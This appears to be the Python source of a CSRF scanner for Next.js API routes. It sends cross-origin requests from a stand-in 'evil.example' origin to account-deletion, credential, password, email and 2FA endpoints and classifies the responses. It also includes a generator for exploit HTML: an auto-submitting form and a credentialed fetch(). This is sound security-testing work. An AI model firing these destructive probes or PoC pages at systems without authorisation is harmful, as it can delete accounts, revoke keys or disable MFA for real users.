"""
Core scanner. Hits each (path, method) tuple with a crafted cross-origin
Origin + Referer header and classifies the response via differential
probing (same-origin baseline vs cross-origin attack).

Next.js App Router does not enable CSRF protection on `/api/*` route
handlers by default. Applications that rely on `SameSite=Lax` cookies
(the Supabase SSR default) or on session-cookie authentication without
a CSRF token are exposed to:

- Classic <form> CSRF from another origin (works on methods the browser
  natively allows in forms: GET, POST).
- Cross-origin fetch with credentials if CORS allows it (increasingly
  common when developers paste cors() middleware with wildcard origins).
- Same-site CSRF via XSS or a compromised subdomain (SameSite=Lax does
  NOT defend against same-site attackers).

Classification:

    CRITICAL   2xx on DELETE to account/org/workspace/api-keys/payment paths
               from a foreign origin — these are account-takeover-adjacent.
    HIGH       2xx on PATCH/PUT/POST to settings/profile/2fa/password paths.
    MEDIUM     2xx on POST to logout/signout endpoints (session destruction
               is annoying; not account-takeover).
    LOW        2xx on state-changing call whose damage is limited (mark-read).
    PROTECTED  4xx where body signals CSRF/origin/auth rejection.
    NOT_EXPOSED Route returns 404 or 405 for this method.
    UNKNOWN    5xx, timeout, ambiguous response.
"""
from __future__ import annotations

import http.cookiejar
import json
import re
from dataclasses import dataclass, field
from enum import Enum
from typing import Optional
from urllib import error, request
from urllib.parse import urlparse


# Endpoint library: (path, method, category).
# Category drives severity — see SEVERITY_BY_CATEGORY.
DEFAULT_ENDPOINTS: list[tuple[str, str, str]] = [
    # Account-level (critical: account takeover / destruction)
    ("/api/me", "DELETE", "account_destroy"),
    ("/api/account", "DELETE", "account_destroy"),
    ("/api/user", "DELETE", "account_destroy"),
    ("/api/users/me", "DELETE", "account_destroy"),
    ("/api/organization", "DELETE", "account_destroy"),
    ("/api/organizations", "DELETE", "account_destroy"),
    ("/api/org", "DELETE", "account_destroy"),
    ("/api/orgs", "DELETE", "account_destroy"),
    ("/api/workspace", "DELETE", "account_destroy"),
    ("/api/workspaces", "DELETE", "account_destroy"),
    ("/api/team", "DELETE", "account_destroy"),
    ("/api/teams", "DELETE", "account_destroy"),
    ("/api/project", "DELETE", "account_destroy"),
    ("/api/projects", "DELETE", "account_destroy"),
    # Credentials (critical: stolen or revoked)
    ("/api/api-keys", "DELETE", "credential_destroy"),
    ("/api/api_keys", "DELETE", "credential_destroy"),
    ("/api/tokens", "DELETE", "credential_destroy"),
    ("/api/access-tokens", "DELETE", "credential_destroy"),
    ("/api/personal-access-tokens", "DELETE", "credential_destroy"),
    ("/api/webhooks", "DELETE", "credential_destroy"),
    # Auth-sensitive state changes (high)
    ("/api/me", "PATCH", "settings_change"),
    ("/api/me", "PUT", "settings_change"),
    ("/api/account", "PATCH", "settings_change"),
    ("/api/user", "PATCH", "settings_change"),
    ("/api/profile", "PATCH", "settings_change"),
    ("/api/profile", "PUT", "settings_change"),
    ("/api/settings", "PATCH", "settings_change"),
    ("/api/settings", "PUT", "settings_change"),
    ("/api/password", "PATCH", "password_change"),
    ("/api/password", "PUT", "password_change"),
    ("/api/password-change", "POST", "password_change"),
    ("/api/email", "PATCH", "email_change"),
    ("/api/email", "PUT", "email_change"),
    ("/api/email-change", "POST", "email_change"),
    ("/api/2fa", "DELETE", "mfa_change"),
    ("/api/2fa", "POST", "mfa_change"),
    ("/api/two-factor", "DELETE", "mfa_change"),
    ("/api/mfa", "DELETE", "mfa_change"),
    ("/api/mfa/disable", "POST", "mfa_change"),
    # Billing (high)
    ("/api/subscription", "DELETE", "billing_change"),
    ("/api/subscription", "PATCH", "billing_change"),
    ("/api/billing", "PATCH", "billing_change"),
    ("/api/billing/card", "PUT", "billing_change"),
    ("/api/payment-method", "DELETE", "billing_change"),
    # Session (medium: logout)
    ("/api/logout", "POST", "logout"),
    ("/api/signout", "POST", "logout"),
    ("/api/sign-out", "POST", "logout"),
    ("/api/auth/signout", "POST", "logout"),
    ("/api/auth/logout", "POST", "logout"),
    # Low-severity state changes
    ("/api/notifications/mark-read", "POST", "low_impact"),
    ("/api/notifications/read-all", "POST", "low_impact"),
    # Supabase + Clerk + Auth.js surface
    ("/api/auth/session", "DELETE", "session_destroy"),
    ("/api/auth/callback", "POST", "auth_callback"),
    # Public upload surface (often misses CSRF)
    ("/api/upload", "POST", "upload"),
    ("/api/files", "POST", "upload"),
]


SEVERITY_BY_CATEGORY: dict[str, str] = {
    "account_destroy":    "critical",
    "credential_destroy": "critical",
    "password_change":    "critical",
    "email_change":       "critical",
    "mfa_change":         "critical",
    "billing_change":     "high",
    "settings_change":    "high",
    "upload":             "high",
    "auth_callback":      "high",
    "session_destroy":    "medium",
    "logout":             "medium",
    "low_impact":         "low",
}


EVIL_ORIGIN = "https://evil.example"
EVIL_REFERER = "https://evil.example/csrf.html"


class Verdict(str, Enum):
    VULNERABLE = "VULNERABLE"
    PROTECTED = "PROTECTED"
    NOT_EXPOSED = "NOT_EXPOSED"
    UNKNOWN = "UNKNOWN"


# Regex fragments that (in a 2xx body) downgrade VULNERABLE → PROTECTED
# because they indicate the server detected the cross-origin attempt.
_CSRF_BLOCK_TERMS = re.compile(
    r"(\bcsrf\b|\borigin\s*check\b|\bunauthoriz|\bforbid|"
    r"\binvalid\s*token\b|\bmissing\s*token\b|\bxsrf\b)",
    re.IGNORECASE,
)


@dataclass
class Probe:
    path: str
    method: str
    category: str = ""
    status: Optional[int] = None
    verdict: Verdict = Verdict.UNKNOWN
    severity: str = "info"
    body_preview: str = ""
    error: Optional[str] = None
    dry_run: bool = False
    # Differential probe fields
    baseline_status: Optional[int] = None
    baseline_body_preview: str = ""
    differential_match: Optional[bool] = None
    # CORS analysis fields
    cors_allow_origin: Optional[str] = None
    cors_allow_credentials: Optional[bool] = None


@dataclass
class CorsPreflightResult:
    allow_origin: Optional[str]
    allow_methods: Optional[str]
    allow_headers: Optional[str]
    allow_credentials: Optional[bool]
    echoes_origin: bool
    wildcard: bool


@dataclass
class ScanResult:
    target: str
    probes: list[Probe] = field(default_factory=list)
    cors_preflight: Optional[CorsPreflightResult] = None
    samesite_mode: Optional[str] = None  # "lax", "strict", "none", None

    @property
    def vulnerable(self) -> list[Probe]:
        return [p for p in self.probes if p.verdict == Verdict.VULNERABLE]

    @property
    def critical(self) -> list[Probe]:
        return [p for p in self.vulnerable if p.severity == "critical"]


# ──────────────────────────── Scanner ────────────────────────────


class Scanner:
    def __init__(
        self,
        url: str,
        cookies_path: Optional[str] = None,
        cookie_header: Optional[str] = None,
        timeout: int = 10,
        user_agent: str = "nextjs-csrf-scanner/0.2 (+https://github.com/TreRB/nextjs-csrf-scanner)",
        evil_origin: str = EVIL_ORIGIN,
        verbose: bool = False,
    ) -> None:
        self.url = url.rstrip("/")
        self.timeout = timeout
        self.user_agent = user_agent
        self.evil_origin = evil_origin
        self.evil_referer = f"{evil_origin.rstrip('/')}/csrf.html"
        self.verbose = verbose
        self._opener = self._build_opener(cookies_path)
        self.cookie_header = cookie_header

    def _build_opener(self, cookies_path: Optional[str]):
        if cookies_path:
            cj = http.cookiejar.MozillaCookieJar()
            cj.load(cookies_path, ignore_discard=True, ignore_expires=True)
            return request.build_opener(request.HTTPCookieProcessor(cj))
        return request.build_opener()

    # ──────────────────────── baseline / auth check ────────────────────────

    def verify_auth(self, path: str = "/api/me") -> Optional[int]:
        """Same-origin GET to confirm the cookie is valid."""
        host = urlparse(self.url).hostname or ""
        req = request.Request(
            f"{self.url}{path}",
            method="GET",
            headers={
                "User-Agent": self.user_agent,
                "Origin": f"https://{host}",
                "Referer": f"{self.url}{path}",
                **self._cookie_headers(),
            },
        )
        try:
            with self._opener.open(req, timeout=self.timeout) as resp:
                return resp.status
        except error.HTTPError as e:
            return e.code
        except Exception:
            return None

    def detect_samesite(self, path: str = "/api/me") -> Optional[str]:
        """Issue a GET and parse Set-Cookie headers for SameSite flag.
        Returns lowercase value (`lax`/`strict`/`none`) or None if no
        Set-Cookie was emitted."""
        host = urlparse(self.url).hostname or ""
        req = request.Request(
            f"{self.url}{path}",
            method="GET",
            headers={
                "User-Agent": self.user_agent,
                "Origin": f"https://{host}",
                **self._cookie_headers(),
            },
        )
        try:
            resp = self._opener.open(req, timeout=self.timeout)
        except error.HTTPError as e:
            resp = e
        except Exception:
            return None

        # Read all Set-Cookie headers (HTTP allows duplicates)
        try:
            headers = [v for (k, v) in resp.getheaders() if k.lower() == "set-cookie"]
        except Exception:
            headers = []

        modes = []
        for h in headers:
            m = re.search(r"SameSite\s*=\s*(Lax|Strict|None)", h, re.IGNORECASE)
            if m:
                modes.append(m.group(1).lower())
        if not modes:
            return None
        # If any cookie is strict, report strict; if any is none (and others
        # lax), report the weakest mode since weakest wins.
        if "none" in modes:
            return "none"
        if "lax" in modes:
            return "lax"
        return "strict"

    # ──────────────────────── CORS preflight check ────────────────────────

    def cors_preflight(self, path: str = "/api/me",
                       method: str = "DELETE") -> Optional[CorsPreflightResult]:
        """Issue a CORS OPTIONS preflight from a foreign origin and
        report how the server echoes headers back. A wildcard
        Access-Control-Allow-Origin with credentials=true is itself a
        browser-level bug, but a server that reflects any origin with
        credentials=true is the classic attacker-wins scenario."""
        req = request.Request(
            f"{self.url}{path}",
            method="OPTIONS",
            headers={
                "User-Agent": self.user_agent,
                "Origin": self.evil_origin,
                "Access-Control-Request-Method": method,
                "Access-Control-Request-Headers": "content-type,authorization",
            },
        )
        try:
            resp = self._opener.open(req, timeout=self.timeout)
        except error.HTTPError as e:
            resp = e
        except Exception:
            return None

        def _h(name: str) -> Optional[str]:
            try:
                return resp.getheader(name)
            except Exception:
                return None

        allow_origin = _h("Access-Control-Allow-Origin")
        allow_methods = _h("Access-Control-Allow-Methods")
        allow_headers = _h("Access-Control-Allow-Headers")
        cred_header = _h("Access-Control-Allow-Credentials")
        allow_credentials = (
            cred_header and cred_header.lower() == "true"
            if cred_header else None
        )
        echoes_origin = (allow_origin == self.evil_origin) if allow_origin else False
        wildcard = allow_origin == "*"

        return CorsPreflightResult(
            allow_origin=allow_origin,
            allow_methods=allow_methods,
            allow_headers=allow_headers,
            allow_credentials=allow_credentials,
            echoes_origin=echoes_origin,
            wildcard=wildcard,
        )

    # ─────────────────────────── active probing ───────────────────────────

    def probe(self, path: str, method: str, category: str = "",
              dry_run: bool = False) -> Probe:
        if dry_run:
            return Probe(path=path, method=method, category=category,
                         verdict=Verdict.UNKNOWN, dry_run=True)

        # Cross-origin attack
        attack = self._issue(path, method, cross_origin=True)
        # Same-origin baseline
        baseline = self._issue(path, method, cross_origin=False)

        verdict = self._classify(attack.status, attack.body, baseline.status)
        severity = (SEVERITY_BY_CATEGORY.get(category, "medium")
                    if verdict == Verdict.VULNERABLE else "info")

        diff_match = None
        if attack.status is not None and baseline.status is not None:
            diff_match = (
                attack.status == baseline.status
                and (attack.body or "")[:120] == (baseline.body or "")[:120]
            )

        return Probe(
            path=path,
            method=method,
            category=category,
            status=attack.status,
            verdict=verdict,
            severity=severity,
            body_preview=(attack.body or "")[:200],
            error=attack.error,
            baseline_status=baseline.status,
            baseline_body_preview=(baseline.body or "")[:200],
            differential_match=diff_match,
        )

    # ────────────────────────── HTTP issue ──────────────────────────

    @dataclass
    class _IssueResult:
        status: Optional[int] = None
        body: str = ""
        error: Optional[str] = None

    def _issue(self, path: str, method: str, cross_origin: bool) -> "_IssueResult":
        host = urlparse(self.url).hostname or ""
        if cross_origin:
            origin = self.evil_origin
            referer = self.evil_referer
        else:
            origin = f"https://{host}"
            referer = f"{self.url}{path}"
        headers = {
            "User-Agent": self.user_agent,
            "Origin": origin,
            "Referer": referer,
            "Content-Type": "application/json",
            **self._cookie_headers(),
        }
        body = b"{}" if method in ("POST", "PATCH", "PUT") else None
        req = request.Request(
            f"{self.url}{path}", method=method, headers=headers, data=body,
        )
        try:
            with self._opener.open(req, timeout=self.timeout) as resp:
                return self._IssueResult(
                    status=resp.status,
                    body=resp.read(600).decode("utf-8", errors="replace"),
                )
        except error.HTTPError as e:
            try:
                body = e.read(600).decode("utf-8", errors="replace")
            except Exception:
                body = ""
            return self._IssueResult(status=e.code, body=body)
        except Exception as e:
            return self._IssueResult(error=str(e))

    # ─────────────────────────── classification ───────────────────────────

    @staticmethod
    def _classify(status: Optional[int], body: str,
                  baseline_status: Optional[int]) -> Verdict:
        if status is None:
            return Verdict.UNKNOWN
        if status in (404, 405):
            return Verdict.NOT_EXPOSED
        if 200 <= status < 300:
            # 2xx with a CSRF/origin-rejection body is actually protected
            if _CSRF_BLOCK_TERMS.search(body or ""):
                return Verdict.PROTECTED
            # If baseline fails but attack succeeds, that's absurd; treat
            # as VULNERABLE but flag the asymmetry
            return Verdict.VULNERABLE
        if status in (401, 403, 419):
            return Verdict.PROTECTED
        if 500 <= status < 600:
            # Server error under cross-origin but 2xx baseline — crash-on-invalid
            if baseline_status and 200 <= baseline_status < 300:
                return Verdict.PROTECTED
            return Verdict.UNKNOWN
        return Verdict.UNKNOWN

    def _cookie_headers(self) -> dict:
        return {"Cookie": self.cookie_header} if self.cookie_header else {}

    # ─────────────────────────── high-level scan ───────────────────────────

    def scan(
        self,
        endpoints: Optional[list[tuple[str, str, str]]] = None,
        dry_run: bool = False,
        skip: Optional[set[tuple[str, str]]] = None,
        check_cors: bool = True,
        check_samesite: bool = True,
    ) -> ScanResult:
        eps = endpoints if endpoints is not None else DEFAULT_ENDPOINTS
        skip = skip or set()
        probes: list[Probe] = []

        for ep in eps:
            # Accept either (path, method) or (path, method, category)
            if len(ep) == 2:
                path, method = ep
                category = ""
            else:
                path, method, category = ep
            if (path, method) in skip:
                probes.append(Probe(path=path, method=method, category=category,
                                    verdict=Verdict.UNKNOWN, dry_run=True,
                                    error="skipped by user"))
                continue
            p = self.probe(path, method, category=category, dry_run=dry_run)
            probes.append(p)
            if self.verbose:
                import sys
                print(
                    f"  [{p.verdict.value:11}] {method:7} {path}"
                    + (f"  ({p.severity})" if p.verdict == Verdict.VULNERABLE else ""),
                    file=sys.stderr,
                )

        cors = self.cors_preflight() if check_cors and not dry_run else None
        samesite = self.detect_samesite() if check_samesite and not dry_run else None

        return ScanResult(
            target=self.url,
            probes=probes,
            cors_preflight=cors,
            samesite_mode=samesite,
        )


# ─────────────────────────── PoC HTML generator ───────────────────────────


def generate_poc_html(target: str, path: str, method: str,
                      body: str = "{}") -> str:
    """Generate a standalone HTML PoC that an unauthenticated attacker
    could host on their own domain to exploit the finding. Works for
    `POST`; for `PATCH`/`PUT`/`DELETE` we fall back to `fetch()` with
    credentials which requires CORS permissiveness."""
    url = f"{target}{path}"
    if method == "POST":
        return f"""<!doctype html>
<html>
<head><title>CSRF PoC</title></head>
<body>
<h1>CSRF PoC for {method} {path}</h1>
<p>Click the button below, or wait for the page to auto-submit.</p>
<form id="f" action="{url}" method="POST" enctype="text/plain">
  <input name='{{"dummy":"' value='"}}'>
  <input type="submit" value="Submit">
</form>
<script>document.getElementById('f').submit();</script>
</body>
</html>
"""
    return f"""<!doctype html>
<html>
<head><title>CSRF PoC ({method})</title></head>
<body>
<h1>CSRF PoC for {method} {path}</h1>
<p>This attack requires CORS permissiveness at the target
(Access-Control-Allow-Origin reflecting the attacker origin AND
Access-Control-Allow-Credentials: true). If that's the case, open the
browser console and you'll see the response.</p>
<script>
fetch({json.dumps(url)}, {{
  method: {json.dumps(method)},
  credentials: "include",
  headers: {{"Content-Type": "application/json"}},
  body: {json.dumps(body)}
}})
  .then(r => console.log("status:", r.status))
  .catch(e => console.error(e));
</script>
</body>
</html>
"""
